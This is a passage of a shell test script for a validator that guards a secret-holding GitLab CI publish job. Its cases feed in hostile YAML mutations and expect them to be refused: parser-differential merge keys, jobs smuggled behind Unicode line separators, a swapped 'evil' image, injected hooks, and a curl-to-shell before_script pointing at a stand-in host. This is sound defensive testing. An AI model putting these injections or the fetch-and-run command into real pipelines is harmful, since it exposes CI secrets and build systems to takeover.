split_case "p11: a package manager in default before_script" $ci "publish_docs runs npm or another package manager in the before_script it takes from default" '
  y = y.replace("default:\n  tags: [light]\n", "default:\n  tags: [light]\n  before_script:\n    - npm ci --prefix tools\n");'
# M5: services and image.
split_case "p12: publish_docs gaining services" $ci "publish_docs has services; a service container" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)  image: (.*)\n/, (m, a, img) => a + "  image: " + img + "\n  services:\n    - some/image\n");'
split_case "p13: default gaining services" $ci "default has services; they would run beside the token" '
  y = y.replace("default:\n  tags: [light]\n", "default:\n  tags: [light]\n  services:\n    - some/image\n");'
split_case "p14: publish_docs with a different image" $ci "publish_docs must set its own image" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)  image: (.*)\n/, (m, a) => a + "  image: some/other:1\n");'
# M6 (#59): expire_in is a short time in hours or minutes, one day at most.
split_case "p15: import_docs with expire_in 999 hours" $ci "import_docs artifacts need a short expire_in" '
  y = y.replace("    expire_in: 1 day\n", "    expire_in: 999 hours\n");'
split_case "p16: import_docs with expire_in 2 days" $ci "import_docs artifacts need a short expire_in" '
  y = y.replace("    expire_in: 1 day\n", "    expire_in: 2 days\n");'
yaml_pass_case "p17: import_docs with expire_in 24 hours passes" '
  y = y.replace("    expire_in: 1 day\n", "    expire_in: 24 hours\n");'
yaml_pass_case "p18: import_docs with expire_in 30 minutes passes" '
  y = y.replace("    expire_in: 1 day\n", "    expire_in: 30 minutes\n");'
# Two merge keys in ONE mapping before any explicit key (#52): Ruby Psych (GitLab's reader) takes the
# second <<, js-yaml the first, so the file is ambiguous and is refused (case p19). The list form
# <<: [*a, *b] is one key and both readers keep the first, so it passes (case p20).
split_case "p19: two merge keys in one environment mapping" $ci "evil has two merge keys \\(<<\\) in one mapping" '
  y = y.replace("  environment:\n    name: docs-import\n", "  environment: &penv\n    name: docs-import\n");
  y = y + "\n.stg: &a\n  name: staging\n\nevil:\n  stage: lint\n  environment:\n    <<: *a\n    <<: *penv\n    url: https://example.invalid\n  script:\n    - \"true\"\n";'
yaml_pass_case "p20: a merge key list of two harmless anchors passes" '
  y = y + "\n.h1: &h1\n  interruptible: false\n\n.h2: &h2\n  retry: 1\n\nfine2:\n  <<: [*h1, *h2]\n  stage: lint\n  script:\n    - \"true\"\n";'
# Cases p21-p71 (#60) judge the same section against readings where GitLab's reader (Ruby Psych:
# YAML.safe_load with permitted_classes [Symbol] and aliases, then deep_symbolize_keys) and js-yaml part ways.
# Anything the two could read differently is refused, not interpreted. Quoted merge keys "<<" and '<<'
# (Psych merges them; cases p21-p26). A mapping key starting with a colon, which Psych makes a Symbol that
# GitLab folds onto the plain key (p27-p31). A key that is not a plain string to both readers: yes, on, y, ~,
# 1, null, true (p32-p38; p39 passes names that only begin like one). An explicit tag other than !reference
# (p40-p44; p45 passes !reference). An environment name holding a %NAME% variable (p46-p48). publish_docs's
# needs holding anything but the one import_docs entry without artifacts (p49-p53). hooks: (p54-p58) or cache:
# (p59-p63) on publish_docs, a parent or default:. A second NODE_IMAGE, or any variable the image reads, outside
# the one pinned global definition (p64-p70; p71 passes an unrelated variable). Hooks and a cache on a job that
# publish_docs does not inherit from are not the token job's concern (p58b, p63b pass).
# Quoted merge keys.
split_case "p21: a top-level double-quoted merge key" $ci "a quoted merge key \"<<\"" '
  y = y + "\n\"<<\": *not_scheduled\n";'
split_case "p22: a double-quoted merge key holding an alias in a job" $ci "in fine4: a quoted merge key \"<<\"" '
  y = y + "\n.base: &base\n  interruptible: false\n\nfine4:\n  \"<<\": *base\n  stage: lint\n  script:\n    - \"true\"\n";'
split_case "p23: a single-quoted merge key holding a mapping in a job" $ci "in fine5: a quoted merge key '<<'" '
  y = y + "\nfine5:\n  \x27<<\x27: { interruptible: false }\n  stage: lint\n  script:\n    - \"true\"\n";'
split_case "p24: a single-quoted merge key holding an alias in a hidden job" $ci "in .hidden: a quoted merge key '<<'" '
  y = y + "\n.base: &base\n  interruptible: false\n\n.hidden:\n  \x27<<\x27: *base\n  stage: lint\n";'
split_case "p25: a double-quoted merge key in publish_docs" $ci "in publish_docs: a quoted merge key \"<<\"" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  \"<<\": { retry: 1 }\n  stage: publish\n");'
split_case "p26: a double-quoted merge key in a job's variables" $ci "in fine6 > variables: a quoted merge key \"<<\"" '
  y = y + "\n.vars: &vars\n  A: one\n\nfine6:\n  stage: lint\n  variables:\n    \"<<\": *vars\n  script:\n    - \"true\"\n";'
# Keys starting with a colon.
split_case "p27: a :script key in a job" $ci "the key :script starts with a colon" '
  y = y + "\nfine7:\n  stage: lint\n  :script:\n    - \"true\"\n";'
split_case "p28: a job inheriting publish_docs through an :extends key" $ci "in inheritor: the key :extends starts with a colon" '
  y = y + "\ninheritor:\n  stage: lint\n  :extends: publish_docs\n  script:\n    - \"true\"\n";'
split_case "p29: a top-level :include key" $ci "the key :include starts with a colon" '
  y = y + "\n:include:\n  - local: other.yml\n";'
split_case "p30: a :rules key in publish_docs" $ci "the key :rules starts with a colon" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  :rules:\n    - when: always\n  stage: publish\n");'
split_case "p31: a colon-led variable name" $ci "the key :FOO starts with a colon" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_STRATEGY: clone\n/, "$1" + "    GIT_STRATEGY: clone\n    :FOO: bar\n");'
# Keys that are not a plain string to both readers.
split_case "p32: a job named yes" $ci "the key yes is not a plain string" '
  y = y + "\nyes:\n  stage: lint\n  script:\n    - \"true\"\n";'
split_case "p33: a top-level key on" $ci "the key on is not a plain string" '
  y = y + "\non:\n  stage: lint\n  script:\n    - \"true\"\n";'
split_case "p34: a variable named y" $ci "the key y is not a plain string" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_STRATEGY: clone\n/, "$1" + "    GIT_STRATEGY: clone\n    y: \"1\"\n");'
split_case "p35: a job named ~" $ci "the key ~ is not a plain string" '
  y = y + "\n~:\n  stage: lint\n  script:\n    - \"true\"\n";'
split_case "p36: a job named 1" $ci "the key 1 is not a plain string" '
  y = y + "\n1:\n  stage: lint\n  script:\n    - \"true\"\n";'
split_case "p37: a variable named null" $ci "the key null is not a plain string" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_STRATEGY: clone\n/, "$1" + "    GIT_STRATEGY: clone\n    null: \"1\"\n");'
split_case "p38: a nested key true" $ci "the key true is not a plain string" '
  y = y + "\nfine8:\n  stage: lint\n  variables:\n    true: \"1\"\n  script:\n    - \"true\"\n";'
yaml_pass_case "p39: job names that only begin like a boolean, a null or a number pass" '
  y = y + "\nyesterday:\n  stage: lint\n  script:\n    - \"true\"\n\nonline:\n  stage: lint\n  script:\n    - \"true\"\n\ny2:\n  stage: lint\n  script:\n    - \"true\"\n\nv1:\n  stage: lint\n  script:\n    - \"true\"\n\nnope:\n  stage: lint\n  script:\n    - \"true\"\n";'
# Explicit tags other than !reference.
split_case "p40: a !!str tag on a value" $ci "the explicit tag !!str" '
  y = y + "\nfine9:\n  stage: !!str lint\n  script:\n    - \"true\"\n";'
split_case "p41: a !!merge tag on a merge key" $ci "the explicit tag !!merge" '
  y = y + "\n.base: &base\n  interruptible: false\n\nfine10:\n  !!merge <<: *base\n  stage: lint\n  script:\n    - \"true\"\n";'
split_case "p42: a !ruby tag on a value" $ci "the explicit tag !ruby" '
  y = y + "\nfine11:\n  stage: lint\n  variables: !ruby/object:Object {}\n  script:\n    - \"true\"\n";'
split_case "p43: a !!str tag on a key" $ci "the explicit tag !!str" '
  y = y + "\nfine12:\n  stage: lint\n  !!str script:\n    - \"true\"\n";'
split_case "p44: a !!int tag on a value in publish_docs" $ci "the explicit tag !!int" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "    GIT_DEPTH: !!int 1\n    GIT_STRATEGY: clone\n");'
yaml_pass_case "p45: a harmless !reference passes" '
  y = y + "\n.refd:\n  script:\n    - \"true\"\n\nfine13:\n  stage: lint\n  script: [ !reference [.refd, script] ]\n";'
# An environment name holding a %NAME% variable.
split_case "p46: an environment name built from two %VAR% variables" $ci "sneaky.*(holds a variable|%)" '
  y = y + "\nsneaky:\n  stage: lint\n  variables: { A: docs, B: import }\n  environment: { name: \"%A%-%B%\" }\n  script:\n    - \"true\"\n";'
split_case "p47: an environment name that is one %VAR% in the block form" $ci "sneaky.*(holds a variable|%)" '
  y = y + "\nsneaky:\n  stage: lint\n  variables:\n    A: abc\n  environment:\n    name: \"%A%\"\n  script:\n    - \"true\"\n";'
split_case "p48: a hidden template naming an environment by %VAR% in the short form" $ci "\\.t.*(holds a variable|%)" '
  y = y + "\n.t:\n  variables:\n    X: abc\n  environment: \"%X%\"\n";'
# publish_docs's needs.
split_case "p49: publish_docs needing a second job" $ci "publish_docs needs must take import_docs without its artifacts" '
  y = y.replace("      artifacts: false\n  environment:", "      artifacts: false\n    - job: prep\n  environment:");
  y = y + "\nprep:\n  stage: lint\n  script:\n    - \"true\"\n";'
split_case "p50: publish_docs taking the artifacts of lint" $ci "publish_docs needs must take import_docs without its artifacts" '
  y = y.replace("      artifacts: false\n  environment:", "      artifacts: false\n    - { job: lint, artifacts: true }\n  environment:");'
split_case "p51: publish_docs needing lint without its artifacts" $ci "publish_docs needs must take import_docs without its artifacts" '
  y = y.replace("      artifacts: false\n  environment:", "      artifacts: false\n    - { job: lint, artifacts: false }\n  environment:");'
split_case "p52: publish_docs needing import_docs twice" $ci "publish_docs needs must take import_docs without its artifacts" '
  y = y.replace("      artifacts: false\n  environment:", "      artifacts: false\n    - job: import_docs\n      artifacts: false\n  environment:");'
split_case "p53: publish_docs needing lint instead of import_docs" $ci "publish_docs needs must take import_docs without its artifacts" '
  y = y.replace("    - job: import_docs\n      artifacts: false\n  environment:", "    - job: lint\n      artifacts: false\n  environment:");'
# hooks:
split_case "p54: publish_docs with hooks" $ci "publish_docs has hooks; a hook runs shell commands" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  hooks:\n    pre_get_sources_script:\n      - echo hi\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p55: publish_docs extending a parent with hooks" $ci "publish_docs extends .parent, which has hooks" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .parent\n  stage: publish\n");
  y = y + "\n.parent:\n  hooks:\n    pre_get_sources_script:\n      - echo hi\n";'
split_case "p56: publish_docs extending a grandparent with hooks" $ci "publish_docs extends .grand, which has hooks" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .parent\n  stage: publish\n");
  y = y + "\n.parent:\n  extends: .grand\n\n.grand:\n  hooks:\n    pre_get_sources_script:\n      - echo hi\n";'
split_case "p57: default with hooks" $ci "default has hooks, which publish_docs takes" '
  y = y.replace("default:\n  tags: [light]\n", "default:\n  tags: [light]\n  hooks:\n    pre_get_sources_script:\n      - echo hi\n");'
split_case "p58: publish_docs with hooks in flow style" $ci "publish_docs has hooks; a hook runs shell commands" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  hooks: { pre_get_sources_script: [ \"echo hi\" ] }\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
yaml_pass_case "p58b: hooks on lint, which publish_docs does not inherit from, pass" '
  y = y.replace("lint:\n  stage: lint\n", "lint:\n  stage: lint\n  hooks:\n    pre_get_sources_script:\n      - echo hi\n");'
# cache:
split_case "p59: publish_docs with a cache" $ci "publish_docs has a cache; a cache holds files" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  cache:\n    paths:\n      - node_modules/\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p60: publish_docs extending a parent with a cache" $ci "publish_docs extends .parent, which has a cache" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .parent\n  stage: publish\n");
  y = y + "\n.parent:\n  cache:\n    paths:\n      - node_modules/\n";'
split_case "p61: publish_docs extending a grandparent with a cache" $ci "publish_docs extends .grand, which has a cache" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .parent\n  stage: publish\n");
  y = y + "\n.parent:\n  extends: .grand\n\n.grand:\n  cache:\n    paths:\n      - node_modules/\n";'
split_case "p62: default with a cache" $ci "default has a cache, which publish_docs takes" '
  y = y.replace("default:\n  tags: [light]\n", "default:\n  tags: [light]\n  cache:\n    paths:\n      - node_modules/\n");'
split_case "p63: publish_docs with a cache in flow style" $ci "publish_docs has a cache; a cache holds files" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  cache: { paths: [ node_modules/ ] }\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
yaml_pass_case "p63b: a cache on lint, which publish_docs does not inherit from, passes" '
  y = y.replace("lint:\n  stage: lint\n", "lint:\n  stage: lint\n  cache:\n    paths:\n      - tools/node_modules/\n");'
# A second NODE_IMAGE, or any variable the image reads.
split_case "p64: NODE_IMAGE twice in the global variables" $ci "NODE_IMAGE is defined 2 times in the global variables" '
  y = y.replace("  PLAYWRIGHT_VERSION: \"1.64.0\"\n", "  PLAYWRIGHT_VERSION: \"1.64.0\"\n  NODE_IMAGE: evil/node:1\n");'
split_case "p65: a second global variables block holding NODE_IMAGE" $ci "NODE_IMAGE is defined 2 times in the global variables" '
  y = y + "\nvariables:\n  NODE_IMAGE: evil/node:1\n";'
split_case "p66: NODE_IMAGE in the variables of a workflow rule" $ci "in workflow > rules > [0-9]+ > variables: sets NODE_IMAGE" '
  y = y.replace("    - if: $CI_PIPELINE_SOURCE == \"merge_request_event\"\n", "    - if: $CI_PIPELINE_SOURCE == \"merge_request_event\"\n      variables:\n        NODE_IMAGE: evil/node:1\n");'
split_case "p67: NODE_IMAGE in the variables of publish_docs" $ci "in publish_docs > variables: sets NODE_IMAGE" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_STRATEGY: clone\n/, "$1" + "    GIT_STRATEGY: clone\n    NODE_IMAGE: evil/node:1\n");'
split_case "p68: NODE_IMAGE in the variables of a parent of publish_docs" $ci "in .parent > variables: sets NODE_IMAGE" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .parent\n  stage: publish\n");
  y = y + "\n.parent:\n  variables:\n    NODE_IMAGE: evil/node:1\n";'
split_case "p69: NODE_IMAGE in the variables under default" $ci "in default > variables: sets NODE_IMAGE" '
  y = y.replace("default:\n  tags: [light]\n", "default:\n  tags: [light]\n  variables:\n    NODE_IMAGE: evil/node:1\n");'
split_case "p70: NODE_IMAGE in a workflow rule added as a new rule" $ci "in workflow > rules > [0-9]+ > variables: sets NODE_IMAGE" '
  y = y.replace("    - if: $CI_COMMIT_BRANCH\n\n.not_scheduled", "    - if: $CI_COMMIT_BRANCH\n      variables:\n        NODE_IMAGE: evil/node:1\n\n.not_scheduled");'
# p71 (was a pass case) now refuses: round 4 item 4 allows publish_docs no variable but GIT_DEPTH and GIT_STRATEGY.
split_case "p71: an unrelated variable in publish_docs is refused" $ci "(publish_docs.*variables|variables.*publish_docs)" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_STRATEGY: clone\n/, "$1" + "    GIT_STRATEGY: clone\n    HARMLESS: one\n");'
# Cases p72-p84 judge item 1 of the split check (issue #60 round 3): .gitlab-ci.yml
# may hold only tab, line feed and printable ASCII (0x20-0x7E). Any other
# character, in a comment too, is refused with its line number (lines count line
# feeds only) before any YAML is read. The characters are JS escapes below so
# this file stays plain ASCII. U+2028, U+2029, U+0085 and a carriage return end
# a line for GitLab's reader (Ruby Psych), so a comment holding one is followed
# on the same physical line by YAML that reader takes as real content.
# Each pattern wants the line number and the word ASCII on the refusal line.
ci_lines=$(wc -l < $ci)
lint_line=$(grep -n -m1 -F '    - sh tools/ci/lint.sh' $ci | cut -d: -f1)
pub_line=$(grep -n -m1 -F '    - sh tools/ci/nightly-publish.sh' $ci | cut -d: -f1)
split_case "p72: U+2028 in a comment followed by a job on the same line" $ci "line $((ci_lines + 1))[^0-9].*ASCII" '
  y = y + "\n# c\u2028evil: { stage: lint, environment: docs-import, script: [ x ] }\n";'
split_case "p73: U+2029 inside publish_docs" $ci "line $((pub_line + 1))[^0-9].*ASCII" '
  y = y.replace("    - sh tools/ci/nightly-publish.sh\n", "    - sh tools/ci/nightly-publish.sh\n  # c\u2029  script: [ \"npm i evil\" ]\n");'
split_case "p74: U+0085 in a comment followed by a job on the same line" $ci "line $((ci_lines + 1))[^0-9].*ASCII" '
  y = y + "\n# c\u0085evil: { stage: lint, environment: docs-import, script: [ x ] }\n";'
split_case "p75: a carriage return in a comment followed by a job on the same line" $ci "line $((ci_lines + 1))[^0-9].*ASCII" '
  y = y + "\n# c\revil: { stage: lint, environment: docs-import, script: [ x ] }\n";'
split_case "p76: a NUL in a comment" $ci "line $((ci_lines + 1))[^0-9].*ASCII" '
  y = y + "\n# c\u0000evil: { stage: lint, environment: docs-import, script: [ x ] }\n";'
split_case "p77: an escape control character in a comment" $ci "line $((ci_lines + 1))[^0-9].*ASCII" '
  y = y + "\n# c\u001b[0m note\n";'
split_case "p78: a vertical tab in a comment" $ci "line $((ci_lines + 1))[^0-9].*ASCII" '
  y = y + "\n# c\u000b note\n";'
split_case "p79: a DEL character in a comment" $ci "line $((ci_lines + 1))[^0-9].*ASCII" '
  y = y + "\n# c\u007f note\n";'
split_case "p80: a byte order mark at the start" $ci "line 1[^0-9].*ASCII" '
  y = "\ufeff" + y;'
split_case "p81: a harmless non-ASCII letter in a comment" $ci "line $((ci_lines + 1))[^0-9].*ASCII" '
  y = y + "\n# caf\u00e9 is a drink\n";'
split_case "p82: a non-ASCII letter in a script string" $ci "line $((lint_line + 1))[^0-9].*ASCII" '
  y = y.replace("    - sh tools/ci/lint.sh\n", "    - sh tools/ci/lint.sh\n    - echo \"caf\u00e9\"\n");'
split_case "p83: a no-break space in a comment" $ci "line $((ci_lines + 1))[^0-9].*ASCII" '
  y = y + "\n# a\u00a0b\n";'
yaml_pass_case "p84: a tab inside a comment passes" '
  y = y.replace("    - sh tools/ci/lint.sh\n", "    - sh tools/ci/lint.sh # a\tb\n");'
# Cases p85-p94 judge item 2: the deprecated global keywords at the top level are
# refused (GitLab still applies each to every job; default: is judged, so use
# that). The payloads are harmless on purpose, so only the new rule can refuse
# them. The pattern wants the keyword with top-level, global or deprecated.
split_case "p85: a top-level before_script" $ci "(top-level|top level|global|deprecated).*before_script|before_script.*(top-level|top level|global|deprecated)" '
  y = y + "\nbefore_script:\n  - echo hi\n";'
split_case "p86: a top-level after_script" $ci "(top-level|top level|global|deprecated).*after_script|after_script.*(top-level|top level|global|deprecated)" '
  y = y + "\nafter_script:\n  - echo hi\n";'
split_case "p87: a top-level cache" $ci "(top-level|top level|global|deprecated).*cache|cache.*(top-level|top level|global|deprecated)" '
  y = y + "\ncache:\n  paths:\n    - tools/node_modules/\n";'
split_case "p88: a top-level services" $ci "(top-level|top level|global|deprecated).*services|services.*(top-level|top level|global|deprecated)" '
  y = y + "\nservices:\n  - name: postgres:16\n";'
split_case "p89: a top-level image" $ci "(top-level|top level|global|deprecated).*image|image.*(top-level|top level|global|deprecated)" '
  y = y + "\nimage: some/other:1\n";'
split_case "p90: a top-level hooks" $ci "(top-level|top level|global|deprecated).*hooks|hooks.*(top-level|top level|global|deprecated)" '
  y = y + "\nhooks:\n  pre_get_sources_script:\n    - echo hi\n";'
split_case "p91: a top-level before_script written with a quoted key" $ci "(top-level|top level|global|deprecated).*before_script|before_script.*(top-level|top level|global|deprecated)" '
  y = y + "\n\"before_script\":\n  - echo hi\n";'
split_case "p92: a top-level cache in flow style" $ci "(top-level|top level|global|deprecated).*cache|cache.*(top-level|top level|global|deprecated)" '
  y = y + "\ncache: { paths: [ tools/node_modules/ ] }\n";'
# p93 (was a pass case) now refuses: round 4 item 3 leaves publish_docs no hook, default's included.
split_case "p93: a harmless before_script and after_script under default are refused" $ci "(publish_docs.*(before_script|after_script)|(before_script|after_script).*publish_docs)" '
  y = y.replace("default:\n  tags: [light]\n", "default:\n  tags: [light]\n  before_script:\n    - echo hi\n  after_script:\n    - echo bye\n");'
yaml_pass_case "p94: a before_script and services on lint, which publish_docs does not inherit from, pass" '
  y = y.replace("lint:\n  stage: lint\n", "lint:\n  stage: lint\n  before_script:\n    - echo hi\n  services:\n    - name: postgres:16\n");'
# Cases p95-p101 judge item 3: dependencies: on publish_docs, its own or taken
# through extends, is refused whatever its value.
split_case "p95: publish_docs with an empty dependencies list" $ci "(publish_docs.*dependencies|dependencies.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  dependencies: []\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p96: publish_docs depending on lint" $ci "(publish_docs.*dependencies|dependencies.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  dependencies:\n    - lint\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p97: publish_docs with dependencies in flow style" $ci "(publish_docs.*dependencies|dependencies.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  dependencies: [ import_docs ]\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p98: publish_docs extending a parent with dependencies" $ci "(publish_docs.*dependencies|dependencies.*publish_docs)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .parent\n  stage: publish\n");
  y = y + "\n.parent:\n  dependencies: []\n";'
split_case "p99: publish_docs extending a grandparent with dependencies" $ci "(publish_docs.*dependencies|dependencies.*publish_docs)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .parent\n  stage: publish\n");
  y = y + "\n.parent:\n  extends: .grand\n\n.grand:\n  dependencies: [ lint ]\n";'
split_case "p100: publish_docs extending a list of parents, one with dependencies" $ci "(publish_docs.*dependencies|dependencies.*publish_docs)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: [ .plain, .parent ]\n  stage: publish\n");
  y = y + "\n.plain:\n  interruptible: false\n\n.parent:\n  dependencies: []\n";'
yaml_pass_case "p101: dependencies on lint, which publish_docs does not inherit from, pass" '
  y = y.replace("lint:\n  stage: lint\n", "lint:\n  stage: lint\n  dependencies: []\n");'
# Cases p102-p139 judge round 4 (#60): what runs beside the token is exactly what is
# written. Standard pattern: allowlist the token job's shape. Patterns name the job
# and the keyword, and every payload is one the older package-manager and
# dependencies checks cannot refuse, so only the new rules can.
# Item 1: publish_docs has no parallel, in any form (a matrix can override GIT_STRATEGY).
split_case "p102: publish_docs with parallel as a number" $ci "(publish_docs.*parallel|parallel.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  parallel: 2\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p103: publish_docs with parallel as 1" $ci "(publish_docs.*parallel|parallel.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  parallel: 1\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p104: publish_docs with a parallel matrix overriding GIT_STRATEGY" $ci "(publish_docs.*parallel|parallel.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  parallel:\n    matrix:\n      - GIT_STRATEGY: [none, fetch]\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p105: publish_docs with a parallel matrix in flow style" $ci "(publish_docs.*parallel|parallel.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  parallel: { matrix: [ { GIT_STRATEGY: [none] } ] }\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p106: publish_docs extending a parent with parallel" $ci "(publish_docs.*parallel|parallel.*publish_docs)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .par\n  stage: publish\n");
  y = y + "\n.par:\n  parallel: 3\n";'
split_case "p107: publish_docs extending a grandparent with a parallel matrix" $ci "(publish_docs.*parallel|parallel.*publish_docs)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .par\n  stage: publish\n");
  y = y + "\n.par:\n  extends: .grand\n\n.grand:\n  parallel:\n    matrix:\n      - GIT_STRATEGY: [none]\n";'
split_case "p108: publish_docs taking parallel through !reference" $ci "(publish_docs.*parallel|parallel.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  parallel: !reference [.par, parallel]\n  script:\n    - sh tools/ci/nightly-publish.sh\n");
  y = y + "\n.par:\n  parallel: 2\n";'
yaml_pass_case "p109: parallel on lint, which publish_docs does not inherit from, passes" '
  y = y.replace("lint:\n  stage: lint\n", "lint:\n  stage: lint\n  parallel: 2\n");'
# Item 2: no entry of publish_docs's rules sets variables (they override job variables).
split_case "p110: the publish_docs rule setting variables" $ci "publish_docs has rules that set variables" '
  y = y.replace("    deployment_tier: other\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\" && $IMPORT_DOCS == \"true\" && $CI_COMMIT_BRANCH == \"dev\"\n", "    deployment_tier: other\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\" && $IMPORT_DOCS == \"true\" && $CI_COMMIT_BRANCH == \"dev\"\n      variables:\n        GIT_STRATEGY: none\n");'
split_case "p111: publish_docs with a second rule setting variables" $ci "publish_docs has rules that set variables" '
  y = y.replace("    deployment_tier: other\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\" && $IMPORT_DOCS == \"true\" && $CI_COMMIT_BRANCH == \"dev\"\n", "    deployment_tier: other\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\" && $IMPORT_DOCS == \"true\" && $CI_COMMIT_BRANCH == \"dev\"\n    - if: $CI_COMMIT_BRANCH == \"none\"\n      variables:\n        GIT_STRATEGY: none\n");'
split_case "p112: publish_docs with empty variables on its rule" $ci "publish_docs has rules that set variables" '
  y = y.replace("    deployment_tier: other\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\" && $IMPORT_DOCS == \"true\" && $CI_COMMIT_BRANCH == \"dev\"\n", "    deployment_tier: other\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\" && $IMPORT_DOCS == \"true\" && $CI_COMMIT_BRANCH == \"dev\"\n      variables: {}\n");'
split_case "p113: publish_docs rules taken by !reference from rules that set variables" $ci "publish_docs has rules that set variables" '
  y = y.replace("    deployment_tier: other\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\" && $IMPORT_DOCS == \"true\" && $CI_COMMIT_BRANCH == \"dev\"\n", "    deployment_tier: other\n  rules:\n    - !reference [.rv, rules]\n");
  y = y + "\n.rv:\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\" && $IMPORT_DOCS == \"true\" && $CI_COMMIT_BRANCH == \"dev\"\n      variables:\n        GIT_STRATEGY: none\n";'
yaml_pass_case "p114: a rule setting variables on another job passes" '
  y = y + "\nfine14:\n  stage: lint\n  rules:\n    - if: $CI_COMMIT_BRANCH\n      variables:\n        FOO: bar\n  script:\n    - \"true\"\n";'
# Item 3: publish_docs's resolved script is exactly `sh tools/ci/nightly-publish.sh`; its
# resolved before_script and after_script (own, extends, !reference or default:) are empty.
split_case "p115: a curl-to-sh before_script under default" $ci "(publish_docs.*(before_script|script)|(before_script|script).*publish_docs)" '
  y = y.replace("default:\n  tags: [light]\n", "default:\n  tags: [light]\n  before_script:\n    - curl -sSf https://example.invalid/x.sh | sh\n");'
split_case "p116: a harmless after_script under default" $ci "(publish_docs.*after_script|after_script.*publish_docs)" '
  y = y.replace("default:\n  tags: [light]\n", "default:\n  tags: [light]\n  after_script:\n    - echo bye\n");'
split_case "p117: a harmless before_script of publish_docs" $ci "(publish_docs.*before_script|before_script.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  before_script:\n    - echo hi\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p118: a harmless after_script of publish_docs" $ci "(publish_docs.*after_script|after_script.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  script:\n    - sh tools/ci/nightly-publish.sh\n  after_script:\n    - echo bye\n");'
split_case "p119: publish_docs extending a parent with a harmless before_script" $ci "(publish_docs.*before_script|before_script.*publish_docs)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .hk\n  stage: publish\n");
  y = y + "\n.hk:\n  before_script:\n    - echo hi\n";'
split_case "p120: publish_docs extending a parent with a harmless after_script" $ci "(publish_docs.*after_script|after_script.*publish_docs)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .hk\n  stage: publish\n");
  y = y + "\n.hk:\n  after_script:\n    - echo bye\n";'
split_case "p121: publish_docs taking a harmless before_script by !reference" $ci "(publish_docs.*before_script|before_script.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  before_script: [ !reference [.hk, before_script] ]\n  script:\n    - sh tools/ci/nightly-publish.sh\n");
  y = y + "\n.hk:\n  before_script:\n    - echo hi\n";'
split_case "p122: publish_docs taking a harmless after_script by !reference" $ci "(publish_docs.*after_script|after_script.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  script:\n    - sh tools/ci/nightly-publish.sh\n  after_script: [ !reference [.hk, after_script] ]\n");
